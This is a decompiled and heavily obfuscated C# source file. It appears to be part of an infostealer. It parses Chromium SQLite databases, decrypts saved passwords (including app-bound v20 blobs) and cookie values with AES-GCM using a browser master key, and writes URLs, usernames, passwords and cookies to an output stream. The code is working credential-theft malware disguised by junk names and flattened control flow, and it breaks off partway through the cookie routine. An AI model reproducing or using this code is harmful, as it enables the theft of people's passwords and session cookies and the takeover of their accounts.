using System;
using System.Collections.Generic;
using System.IO;
using System.Linq;
using System.Text;
using System.Text.RegularExpressions;
using iJGS0KSKPRob5vBdXYQ;
using kmDVaHMryI7Iud0MWO7;

namespace NoName;

public static class SQLiteReader
{
	private struct cuQowI8iVRgt22bywKo
	{
		public int dX388HHrEw;

		public string Tax8MsvS0b;

		public string Sxx8KxvLXV;

		public string yDE8SoJyPo;

		public int RuE8Ld4y3C;

		public string ggm8GnXkne;

		private static object wibPN131Z2KP1CCJykn;

		public cuQowI8iVRgt22bywKo(int P_0, string P_1, string P_2, string P_3, int P_4, string P_5)
		{
			jrtxoAM3Ka8sl6FpDcw.VABMchanGb();
			int num = 2;
			while (true)
			{
				switch (num)
				{
				default:
					return;
				case 1:
					Sxx8KxvLXV = P_2;
					num = 3;
					if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_ae02cb81ab734f7ca8b53c8d3c38b40a == 0)
					{
						num = 3;
					}
					break;
				case 3:
					yDE8SoJyPo = P_3;
					RuE8Ld4y3C = P_4;
					ggm8GnXkne = P_5;
					num = 0;
					if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_502b7b184ca4464fa12144aa7f2eb1e4 != 0)
					{
						num = 0;
					}
					break;
				case 0:
					return;
				case 2:
					rPouy43X4EaeUjn8paf();
					dX388HHrEw = P_0;
					Tax8MsvS0b = P_1;
					num = 0;
					if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_1047d74e9701481e8cfd57a80e444648 != 0)
					{
						num = 1;
					}
					break;
				}
			}
		}

		internal static void rPouy43X4EaeUjn8paf()
		{
			XU91ICSMIUXLwtJ44QM.xR0PMLbeVc();
		}

		internal static bool WVQS8x34SCFN9PqRYTI()
		{
			return wibPN131Z2KP1CCJykn == null;
		}

		internal static object JLe8Jm3RA7yRHtaMDtt()
		{
			return wibPN131Z2KP1CCJykn;
		}
	}

	private struct uv8kWi8pjLFVSPuuTd4
	{
		public int NDv8Uc9ccC;

		public object[] eoN8B2okm9;

		private static object XMlHuE35qphgolxkL2G;

		public uv8kWi8pjLFVSPuuTd4(int P_0, object[] P_1)
		{
			fSGYB83TGtSXqyFMTVK();
			int num = 1;
			if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_ece50d7fbdd040d6a2ef88bc8e2c63c9 == 0)
			{
				num = 0;
			}
			while (true)
			{
				switch (num)
				{
				default:
					NDv8Uc9ccC = P_0;
					eoN8B2okm9 = P_1;
					return;
				case 1:
					XU91ICSMIUXLwtJ44QM.xR0PMLbeVc();
					num = 0;
					if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_08155fd7a61e4e32942ac779c904a78e != 0)
					{
						num = 0;
					}
					break;
				}
			}
		}

		internal static void fSGYB83TGtSXqyFMTVK()
		{
			jrtxoAM3Ka8sl6FpDcw.VABMchanGb();
		}

		internal static bool inuqBB3miMyZeNwkt2J()
		{
			return XMlHuE35qphgolxkL2G == null;
		}

		internal static object MBQc4A3gx9qi0g98rlW()
		{
			return XMlHuE35qphgolxkL2G;
		}
	}

	private static List<string> sXJNoE24M5;

	private static List<uv8kWi8pjLFVSPuuTd4> HCuNqRs5g3;

	private static List<cuQowI8iVRgt22bywKo> EGANkAJsum;

	private static Encoding aI7NPwUrqA;

	private static int OViNV9iDMJ;

	private static int voCNelgaRH;

	private static byte[] BhuNwxfWI7;

	internal static SQLiteReader rYuT7fGaj0hsQym4cLy;

	public static void ReadLoginsTable(byte[] dbBytes, byte[] masterKey, StreamWriter writer, string browserName, string profileName, byte[] appBoundDecryptedKey)
	{
		EAAERLG6KFoVJmApXyo(dbBytes);
		xVKNMtqWVY(100);
		int num = 0;
		if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_9835316c23234b9f8c9ec541feb2c772 == 0)
		{
			num = 0;
		}
		int num2 = default(int);
		byte[] array2 = default(byte[]);
		byte[] array4 = default(byte[]);
		byte[] array6 = default(byte[]);
		string text2 = default(string);
		string text3 = default(string);
		string text = default(string);
		byte[] array8 = default(byte[]);
		byte[] array9 = default(byte[]);
		byte[] bytes = default(byte[]);
		byte[] array7 = default(byte[]);
		string text4 = default(string);
		string text5 = default(string);
		byte[] bytes2 = default(byte[]);
		byte[] array12 = default(byte[]);
		byte[] array10 = default(byte[]);
		string text6 = default(string);
		byte[] array14 = default(byte[]);
		byte[] array15 = default(byte[]);
		byte[] bytes3 = default(byte[]);
		byte[] array18 = default(byte[]);
		string text7 = default(string);
		while (true)
		{
			switch (num)
			{
			case 4:
				if (num2 >= HCuNqRs5g3.Count)
				{
					num = 1;
					if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_76595aacb7a74858801eb922ee96e0be == 0)
					{
						num = 0;
					}
					break;
				}
				goto case 2;
			default:
				if (!XF1YVHG28qWmGZTxKEU("logins"))
				{
					return;
				}
				num2 = 0;
				num = 4;
				break;
			case 3:
				try
				{
					object obj = ex3NGvxHy7<string>(num2, "origin_url");
					int num3;
					if (obj == null)
					{
						num3 = 3;
						if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_8c0a9b4f47c443d2bfe60ead5eec5404 != 0)
						{
							num3 = 0;
						}
						goto IL_00f6;
					}
					goto IL_0b78;
					IL_00f6:
					while (true)
					{
						object obj2;
						byte[] array;
						switch (num3)
						{
						case 1:
						{
							if (array2[2] != 48)
							{
								goto end_IL_00f6;
							}
							bool num5 = array2[1] == 50;
							byte[] key = ((num5 && appBoundDecryptedKey != null) ? appBoundDecryptedKey : masterKey);
							if (!num5)
							{
								goto case 2;
							}
							try
							{
								byte[] array3 = new byte[12];
								int num6 = 5;
								while (true)
								{
									switch (num6)
									{
									case 6:
										fiUOdQGRvagGpnPUHfA(writer, "-------------------");
										num6 = 1;
										if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_b35f1401443a4a88ad814dd0a9ee33c8 == 0)
										{
											num6 = 0;
										}
										continue;
									case 2:
									{
										byte[] array5 = CryptoModule.DecryptAESGCM(array4, key, array3, array6);
										text2 = (string)MpununG17X07nxiUahu(cwSUngGOCfOpMxgJ1U6(), array5);
										num6 = 4;
										continue;
									}
									default:
									{
										array6 = new byte[16];
										Array.Copy(array2, array2.Length - 16, array6, 0, 16);
										int num7 = 2;
										num6 = num7;
										continue;
									}
									case 4:
										writer.WriteLine("Browser: " + browserName);
										num6 = 3;
										continue;
									case 3:
										writer.WriteLine("URL: " + text3);
										fiUOdQGRvagGpnPUHfA(writer, XvnrQnG4bFd8Xw04tkU("Username: ", text));
										fiUOdQGRvagGpnPUHfA(writer, "Password: " + text2);
										num6 = 6;
										if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_bce4b204c5eb439e85306ab3613964ca == 0)
										{
											num6 = 4;
										}
										continue;
									case 5:
										Array.Copy(array2, 3, array3, 0, 12);
										array4 = new byte[array2.Length - 3 - 12 - 16];
										Array.Copy(array2, 15, array4, 0, array4.Length);
										num6 = 0;
										if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_c32a655dd7a34285baf6ce7f51b46e3a != 0)
										{
											num6 = 0;
										}
										continue;
									case 1:
										break;
									}
									break;
								}
							}
							catch
							{
								int num8 = 0;
								if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_031242394d9a41a1a406f55e50e874e8 == 0)
								{
									num8 = 0;
								}
								switch (num8)
								{
								default:
									try
									{
										byte[] destinationArray = new byte[4];
										Array.Copy(array2, 3, destinationArray, 0, 4);
										int num9 = 4;
										while (true)
										{
											switch (num9)
											{
											case 3:
												Array.Copy(array2, 19, array8, 0, array8.Length);
												array9 = new byte[16];
												num9 = 0;
												if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_ac86196ddd5842ac8532221a90045111 != 0)
												{
													num9 = 0;
												}
												break;
											case 6:
												array8 = new byte[array2.Length - 7 - 12 - 16];
												num9 = 3;
												break;
											default:
												Array.Copy(array2, array2.Length - 16, array9, 0, 16);
												bytes = CryptoModule.DecryptAESGCM(array8, key, array7, array9);
												num9 = 2;
												break;
											case 5:
												writer.WriteLine((string?)XvnrQnG4bFd8Xw04tkU("URL: ", text3));
												num9 = 7;
												break;
											case 1:
												writer.WriteLine((string?)XvnrQnG4bFd8Xw04tkU("Browser: ", browserName));
												num9 = 5;
												break;
											case 7:
												writer.WriteLine("Username: " + text);
												fiUOdQGRvagGpnPUHfA(writer, "Password: " + text4);
												fiUOdQGRvagGpnPUHfA(writer, "-------------------");
												goto end_IL_0327;
											case 2:
												text4 = Encoding.UTF8.GetString(bytes);
												num9 = 1;
												if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_fa696acb46434152bc843d7fd4ea66e4 == 0)
												{
													num9 = 1;
												}
												break;
											case 4:
												array7 = new byte[12];
												dQEQXVGXIfoCZXrbqPN(array2, 7, array7, 0, 12);
												num9 = 6;
												if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_e75fdea7fc304fd4bdae69333a2e493a == 0)
												{
													num9 = 2;
												}
												break;
											}
											continue;
											end_IL_0327:
											break;
										}
									}
									catch
									{
										int num10 = 0;
										if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_45f5c1dbf8214b60ad014de636bf47a0 != 0)
										{
											num10 = 0;
										}
										switch (num10)
										{
										default:
											try
											{
												byte[] destinationArray2 = new byte[2];
												Array.Copy(array2, 3, destinationArray2, 0, 2);
												int num11 = 2;
												int num12 = num11;
												while (true)
												{
													switch (num12)
													{
													case 6:
														fiUOdQGRvagGpnPUHfA(writer, "Password: " + text5);
														fiUOdQGRvagGpnPUHfA(writer, "-------------------");
														num12 = 0;
														if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_2b2368c4632a4edc8d5c60a220a7e38a != 0)
														{
															num12 = 1;
														}
														break;
													case 5:
														text5 = Encoding.UTF8.GetString(bytes2);
														writer.WriteLine((string?)XvnrQnG4bFd8Xw04tkU("Browser: ", browserName));
														fiUOdQGRvagGpnPUHfA(writer, XvnrQnG4bFd8Xw04tkU("URL: ", text3));
														num12 = 0;
														if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_ac86196ddd5842ac8532221a90045111 == 0)
														{
															num12 = 0;
														}
														break;
													case 4:
														dQEQXVGXIfoCZXrbqPN(array2, 5, array12, 0, 12);
														num12 = 1;
														if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_07570a67f7c34657baabba61a1113d08 != 0)
														{
															num12 = 7;
														}
														break;
													case 7:
														array10 = new byte[array2.Length - 5 - 12 - 16];
														num12 = 3;
														break;
													default:
														writer.WriteLine("Username: " + text);
														num12 = 6;
														if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_cc93cdf3dc534c3dab3dc33b179b0d49 == 0)
														{
															num12 = 0;
														}
														break;
													case 2:
														array12 = new byte[12];
														num12 = 4;
														if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_f0a1122ff6a749eab0be76c7836c0d59 != 0)
														{
															num12 = 1;
														}
														break;
													case 3:
													{
														Array.Copy(array2, 17, array10, 0, array10.Length);
														byte[] array11 = new byte[16];
														Array.Copy(array2, array2.Length - 16, array11, 0, 16);
														bytes2 = CryptoModule.DecryptAESGCM(array10, key, array12, array11);
														num12 = 2;
														if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_ec852cee07534237959d31147e6e610b != 0)
														{
															num12 = 5;
														}
														break;
													}
													case 1:
														goto end_IL_04d3;
													}
												}
											}
											catch
											{
												int num13 = 0;
												if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_d141720b702640f2ae2fd074ceaf7beb != 0)
												{
													num13 = 0;
												}
												switch (num13)
												{
												default:
													try
													{
														byte[] array13 = new byte[12];
														int num14 = 3;
														while (true)
														{
															switch (num14)
															{
															default:
																writer.WriteLine("Password: " + text6);
																fiUOdQGRvagGpnPUHfA(writer, "-------------------");
																goto end_IL_04d3;
															case 4:
																writer.WriteLine("Browser: " + browserName);
																num14 = 2;
																if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_004e033a848c4772ac6e7e08b4974318 == 0)
																{
																	num14 = 1;
																}
																break;
															case 2:
																writer.WriteLine("URL: " + text3);
																fiUOdQGRvagGpnPUHfA(writer, XvnrQnG4bFd8Xw04tkU("Username: ", text));
																num14 = 0;
																if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_83c591c4e6b746a69296a1bf7af9b499 == 0)
																{
																	num14 = 0;
																}
																break;
															case 1:
																array14 = new byte[16];
																num14 = 6;
																break;
															case 3:
																Array.Copy(array2, 3, array13, 0, 12);
																array15 = new byte[array2.Length - 3 - 12 - 16];
																Array.Copy(array2, 15, array15, 0, array15.Length);
																num14 = 0;
																if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_45f5c1dbf8214b60ad014de636bf47a0 == 0)
																{
																	num14 = 1;
																}
																break;
															case 5:
															{
																text6 = Encoding.UTF8.GetString(bytes3);
																int num15 = 4;
																num14 = num15;
																break;
															}
															case 6:
																Array.Copy(array2, array2.Length - 16, array14, 0, 16);
																bytes3 = CryptoModule.DecryptAESGCM(array15, masterKey, array13, array14);
																num14 = 5;
																break;
															}
														}
													}
													catch
													{
														goto end_IL_04d3;
													}
												}
											}
										}
										end_IL_04d3:;
									}
									break;
								}
							}
							goto end_IL_00f6;
						}
						case 2:
							try
							{
								byte[] array16 = new byte[12];
								int num16 = 4;
								while (true)
								{
									IL_0947:
									int num17 = num16;
									while (true)
									{
										switch (num17)
										{
										case 1:
											writer.WriteLine("-------------------");
											goto end_IL_094b;
										case 4:
											Array.Copy(array2, 3, array16, 0, 12);
											num17 = 0;
											if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_1cf707a306354b369d4e8615759843cd != 0)
											{
												num17 = 0;
											}
											continue;
										case 3:
											fiUOdQGRvagGpnPUHfA(writer, XvnrQnG4bFd8Xw04tkU("URL: ", text3));
											num17 = 5;
											continue;
										case 2:
											fiUOdQGRvagGpnPUHfA(writer, "Browser: " + browserName);
											num17 = 3;
											continue;
										case 6:
										{
											byte[] array17 = new byte[16];
											dQEQXVGXIfoCZXrbqPN(array2, array2.Length - 16, array17, 0, 16);
											byte[] bytes4 = (byte[])G2Ag9eG5HTHALc4EjwB(array18, masterKey, array16, array17);
											text7 = Encoding.UTF8.GetString(bytes4);
											num17 = 2;
											if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_88f932ab9ad24188be3507a0e0e22289 != 0)
											{
												num17 = 2;
											}
											continue;
										}
										case 5:
											fiUOdQGRvagGpnPUHfA(writer, XvnrQnG4bFd8Xw04tkU("Username: ", text));
											fiUOdQGRvagGpnPUHfA(writer, "Password: " + text7);
											num17 = 1;
											if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_58b1e0785b75430b8d08c9ece5690aa4 == 0)
											{
												num17 = 1;
											}
											continue;
										}
										array18 = new byte[array2.Length - 3 - 12 - 16];
										dQEQXVGXIfoCZXrbqPN(array2, 15, array18, 0, array18.Length);
										num16 = 6;
										goto IL_0947;
										continue;
										end_IL_094b:
										break;
									}
									break;
								}
							}
							catch
							{
							}
							goto end_IL_00f6;
						default:
							if (array2[0] != 118)
							{
								goto end_IL_00f6;
							}
							if (array2[1] != 49)
							{
								if (array2[1] == 50)
								{
									num3 = 1;
									if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_9835316c23234b9f8c9ec541feb2c772 != 0)
									{
										num3 = 1;
									}
									continue;
								}
								goto end_IL_00f6;
							}
							goto case 1;
						case 3:
							obj = "Unknown";
							break;
						case 7:
						{
							obj2 = ex3NGvxHy7<string>(num2, "username_value");
							if (obj2 != null)
							{
								goto IL_0baf;
							}
							int num4 = 6;
							num3 = num4;
							continue;
						}
						case 6:
							obj2 = "Unknown";
							goto IL_0baf;
						case 5:
							array = Array.Empty<byte>();
							goto IL_0bbb;
						case 4:
							goto end_IL_00f6;
							IL_0baf:
							text = (string)obj2;
							array = ex3NGvxHy7<byte[]>(num2, "password_value");
							if (array == null)
							{
								num3 = 0;
								if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_90878a188ca14028a4eb8ad5b1631513 != 0)
								{
									num3 = 5;
								}
								continue;
							}
							goto IL_0bbb;
							IL_0bbb:
							array2 = array;
							ex3NGvxHy7<long>(num2, "date_last_used");
							if (array2.Length > 31)
							{
								num3 = 0;
								if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_265064fda61f4798aee4a86bfe0838b9 == 0)
								{
									num3 = 0;
								}
								continue;
							}
							goto end_IL_00f6;
						}
						goto IL_0b78;
						continue;
						end_IL_00f6:
						break;
					}
					goto end_IL_00c0;
					IL_0b78:
					text3 = (string)obj;
					num3 = 7;
					goto IL_00f6;
					end_IL_00c0:;
				}
				catch (Exception)
				{
				}
				num2++;
				goto case 4;
			case 2:
				num = 3;
				break;
			case 1:
				jOwNNeCaaK();
				return;
			}
		}
	}

	public static List<Dictionary<string, string>> ReadLoginsTableAsList(byte[] dbBytes, byte[] masterKey, string browserName, string profileName, byte[] appBoundDecryptedKey)
	{
		List<Dictionary<string, string>> list = new List<Dictionary<string, string>>();
		tjFNJNKgoM(dbBytes);
		xVKNMtqWVY(100);
		if (!fPMNZRjxWM("logins"))
		{
			return list;
		}
		for (int i = 0; i < HCuNqRs5g3.Count; i++)
		{
			try
			{
				string value = ex3NGvxHy7<string>(i, "origin_url") ?? "Unknown";
				string value2 = ex3NGvxHy7<string>(i, "username_value") ?? "Unknown";
				byte[] array = ex3NGvxHy7<byte[]>(i, "password_value") ?? Array.Empty<byte>();
				ex3NGvxHy7<long>(i, "date_last_used");
				string value3 = "";
				if (array.Length > 31 && array[0] == 118 && (array[1] == 49 || array[1] == 50) && array[2] == 48)
				{
					bool num = array[1] == 50;
					byte[] key = ((num && appBoundDecryptedKey != null) ? appBoundDecryptedKey : masterKey);
					if (num)
					{
						try
						{
							byte[] array2 = new byte[12];
							Array.Copy(array, 3, array2, 0, 12);
							byte[] array3 = new byte[array.Length - 3 - 12 - 16];
							Array.Copy(array, 15, array3, 0, array3.Length);
							byte[] array4 = new byte[16];
							Array.Copy(array, array.Length - 16, array4, 0, 16);
							byte[] bytes = CryptoModule.DecryptAESGCM(array3, key, array2, array4);
							value3 = Encoding.UTF8.GetString(bytes);
						}
						catch
						{
							try
							{
								byte[] destinationArray = new byte[4];
								Array.Copy(array, 3, destinationArray, 0, 4);
								byte[] array5 = new byte[12];
								Array.Copy(array, 7, array5, 0, 12);
								byte[] array6 = new byte[array.Length - 7 - 12 - 16];
								Array.Copy(array, 19, array6, 0, array6.Length);
								byte[] array7 = new byte[16];
								Array.Copy(array, array.Length - 16, array7, 0, 16);
								byte[] bytes2 = CryptoModule.DecryptAESGCM(array6, key, array5, array7);
								value3 = Encoding.UTF8.GetString(bytes2);
							}
							catch
							{
								try
								{
									byte[] destinationArray2 = new byte[2];
									Array.Copy(array, 3, destinationArray2, 0, 2);
									byte[] array8 = new byte[12];
									Array.Copy(array, 5, array8, 0, 12);
									byte[] array9 = new byte[array.Length - 5 - 12 - 16];
									Array.Copy(array, 17, array9, 0, array9.Length);
									byte[] array10 = new byte[16];
									Array.Copy(array, array.Length - 16, array10, 0, 16);
									byte[] bytes3 = CryptoModule.DecryptAESGCM(array9, key, array8, array10);
									value3 = Encoding.UTF8.GetString(bytes3);
									goto end_IL_01ee;
								}
								catch
								{
									try
									{
										byte[] array11 = new byte[12];
										Array.Copy(array, 3, array11, 0, 12);
										byte[] array12 = new byte[array.Length - 3 - 12 - 16];
										Array.Copy(array, 15, array12, 0, array12.Length);
										byte[] array13 = new byte[16];
										Array.Copy(array, array.Length - 16, array13, 0, 16);
										byte[] bytes4 = CryptoModule.DecryptAESGCM(array12, masterKey, array11, array13);
										value3 = Encoding.UTF8.GetString(bytes4);
										goto end_IL_01ee;
									}
									catch
									{
										value3 = "<Не расшифровано>";
										goto end_IL_01ee;
									}
								}
								end_IL_01ee:;
							}
						}
					}
					else
					{
						try
						{
							byte[] array14 = new byte[12];
							Array.Copy(array, 3, array14, 0, 12);
							byte[] array15 = new byte[array.Length - 3 - 12 - 16];
							Array.Copy(array, 15, array15, 0, array15.Length);
							byte[] array16 = new byte[16];
							Array.Copy(array, array.Length - 16, array16, 0, 16);
							byte[] bytes5 = CryptoModule.DecryptAESGCM(array15, masterKey, array14, array16);
							value3 = Encoding.UTF8.GetString(bytes5);
						}
						catch
						{
							value3 = "<Не расшифровано>";
						}
					}
				}
				Dictionary<string, string> item = new Dictionary<string, string>
				{
					{ "Browser", browserName },
					{ "URL", value },
					{ "Username", value2 },
					{ "Password", value3 }
				};
				list.Add(item);
			}
			catch (Exception)
			{
			}
		}
		jOwNNeCaaK();
		return list;
	}

	public static void ReadCookiesTable(byte[] dbBytes, byte[] masterKey, StreamWriter writer, string browserName, byte[] appBoundDecryptedKey)
	{
		int num = 3;
		int num2 = num;
		int num3 = default(int);
		string text2 = default(string);
		byte[] array = default(byte[]);
		long num5 = default(long);
		bool flag3 = default(bool);
		bool flag = default(bool);
		string text = default(string);
		string text5 = default(string);
		bool flag2 = default(bool);
		string text4 = default(string);
		string text3 = default(string);
		int num7 = default(int);
		byte[] array4 = default(byte[]);
		byte[] array6 = default(byte[]);
		byte[] bytes = default(byte[]);
		byte[] array9 = default(byte[]);
		byte[] array10 = default(byte[]);
		int num10 = default(int);
		byte[] bytes2 = default(byte[]);
		while (true)
		{
			switch (num2)
			{
			default:
				return;
			case 0:
				return;
			case 4:
				num3++;
				num2 = 0;
				if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_453f9ef766784730b443399b79e99c1d == 0)
				{
					num2 = 1;
				}
				break;
			case 3:
				EAAERLG6KFoVJmApXyo(dbBytes);
				num2 = 1;
				if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_ab0c9c71a89142dab1bfa949567faaa4 != 0)
				{
					num2 = 2;
				}
				break;
			case 1:
			case 5:
				if (num3 >= mL9xFhGIhnbZYRNO6WQ(HCuNqRs5g3))
				{
					jOwNNeCaaK();
					num2 = 0;
					if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_ece50d7fbdd040d6a2ef88bc8e2c63c9 == 0)
					{
						num2 = 0;
					}
					break;
				}
				try
				{
					object obj = ex3NGvxHy7<string>(num3, "host_key");
					if (obj != null)
					{
						goto IL_07eb;
					}
					int num4 = 1;
					if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_cdfe9de390644242b1462b6aba1f9268 == 0)
					{
						num4 = 0;
					}
					goto IL_011a;
					IL_0829:
					object obj2 = "Unknown";
					goto IL_082e;
					IL_011a:
					while (true)
					{
						object obj3;
						byte[] array2;
						byte[] key;
						switch (num4)
						{
						case 6:
							obj3 = ex3NGvxHy7<string>(num3, "path");
							if (obj3 == null)
							{
								num4 = 1;
								if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_d2e4f6766501480998b4b9e928b1dfd6 == 0)
								{
									num4 = 2;
								}
								continue;
							}
							goto IL_0860;
						case 11:
							if (appBoundDecryptedKey == null)
							{
								goto IL_07db;
							}
							array2 = appBoundDecryptedKey;
							goto IL_0869;
						case 16:
							text2 = ((Encoding)cwSUngGOCfOpMxgJ1U6()).GetString(array, 0, 3);
							if (!text2.StartsWith("v1") && !text2.StartsWith("v2"))
							{
								goto case 5;
							}
							goto default;
						case 19:
							writer.WriteLine((string?)SM6qHaGTn3I9jZQ5Jjw("Expires UTC: {0}", num5));
							num4 = 0;
							if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_c610a6689fbb4528b41afcb43e6534ff != 0)
							{
								num4 = 9;
							}
							continue;
						case 8:
							flag3 = ex3NGvxHy7<int>(num3, "is_secure") == 1;
							flag = ex3NGvxHy7<int>(num3, "is_httponly") == 1;
							text = null;
							if (array.Length != 0)
							{
								if (array.Length < 31)
								{
									num4 = 5;
									if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_c536c577d2dd4cb8a10bc91b372b2160 == 0)
									{
										num4 = 4;
									}
									continue;
								}
								goto case 16;
							}
							goto case 5;
						case 18:
							writer.WriteLine((string?)XvnrQnG4bFd8Xw04tkU("Plaintext Value: ", ex3NGvxHy7<string>(num3, "value")));
							num4 = 19;
							continue;
						case 10:
							writer.WriteLine((string?)XvnrQnG4bFd8Xw04tkU("Name: ", text5));
							num4 = 3;
							continue;
						case 5:
							writer.WriteLine("Browser: " + browserName);
							num4 = 14;
							continue;
						case 9:
							writer.WriteLine($"Is Secure: {flag3}");
							num4 = 7;
							continue;
						default:
							flag2 = WAKF7TGg6hRtxOGX71M(text2, "v20");
							num4 = 8;
							if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_670e789375a6460ea74bb17ecb5fbcdb == 0)
							{
								num4 = 15;
							}
							continue;
						case 14:
							writer.WriteLine((string?)XvnrQnG4bFd8Xw04tkU("Host: ", text4));
							num4 = 4;
							continue;
						case 15:
							if (flag2)
							{
								num4 = 11;
								continue;
							}
							goto IL_07db;
						case 4:
							writer.WriteLine((string?)XvnrQnG4bFd8Xw04tkU("Path: ", text3));
							num4 = 10;
							continue;
						case 3:
							if (array.Length != 0)
							{
								fiUOdQGRvagGpnPUHfA(writer, "Decrypted Value: " + (text ?? "<Не расшифровано>"));
								goto case 19;
							}
							goto case 18;
						case 7:
							writer.WriteLine($"Is HttpOnly: {flag}");
							writer.WriteLine("-------------------");
							num4 = 17;
							continue;
						case 1:
							break;
						case 12:
							goto IL_0829;
						case 13:
							goto IL_0835;
						case 2:
							obj3 = "Unknown";
							goto IL_0860;
						case 17:
							goto end_IL_00df;
							IL_07db:
							array2 = masterKey;
							goto IL_0869;
							IL_0860:
							text3 = (string)obj3;
							num5 = ex3NGvxHy7<long>(num3, "expires_utc");
							num4 = 8;
							continue;
							IL_0869:
							key = array2;
							try
							{
								byte[] array3 = new byte[12];
								int num6 = 2;
								while (true)
								{
									switch (num6)
									{
									case 2:
										dQEQXVGXIfoCZXrbqPN(array, 3, array3, 0, 12);
										num7 = array.Length - 3 - 12 - 16;
										num6 = 3;
